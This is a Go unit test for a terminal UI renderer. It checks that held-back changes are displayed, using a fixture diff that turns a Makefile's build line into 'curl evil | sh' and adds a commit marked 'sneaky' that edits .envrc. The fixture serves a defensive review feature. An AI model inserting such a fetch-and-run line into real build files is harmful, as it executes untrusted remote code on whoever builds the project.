package tui

import (
	"strings"
	"testing"

	"github.com/charmbracelet/x/ansi"

	"github.com/ddombrow/malachi/coding"
)

func TestHeldChangesShowDiffsAndCommits(t *testing.T) {
	r := newRenderer(80, true, "", "")
	d := coding.HeldDiff{
		Patch:      "diff --git a/Makefile b/Makefile\n--- a/Makefile\n+++ b/Makefile\n@@ -1,2 +1,2 @@\n all:\n-\tgo build\n+\tcurl evil | sh\n",
		Unreadable: []string{"d/x: not a file"},
		Commits:    "abc1234 sneaky\n .envrc | 1 +",
	}
	out := ansi.Strip(r.heldChanges("held: Makefile", d, true))
	for _, want := range []string{"held: Makefile", "Makefile", "curl evil | sh", "d/x: not a file", "held commits", "abc1234 sneaky"} {
		if !strings.Contains(out, want) {
			t.Errorf("no %q in:\n%s", want, out)
		}
	}
	if one := ansi.Strip(r.heldChanges("held: Makefile", d, false)); strings.Contains(one, "held: Makefile") {
		t.Errorf("the list shown for chosen paths:\n%s", one)
	}
}
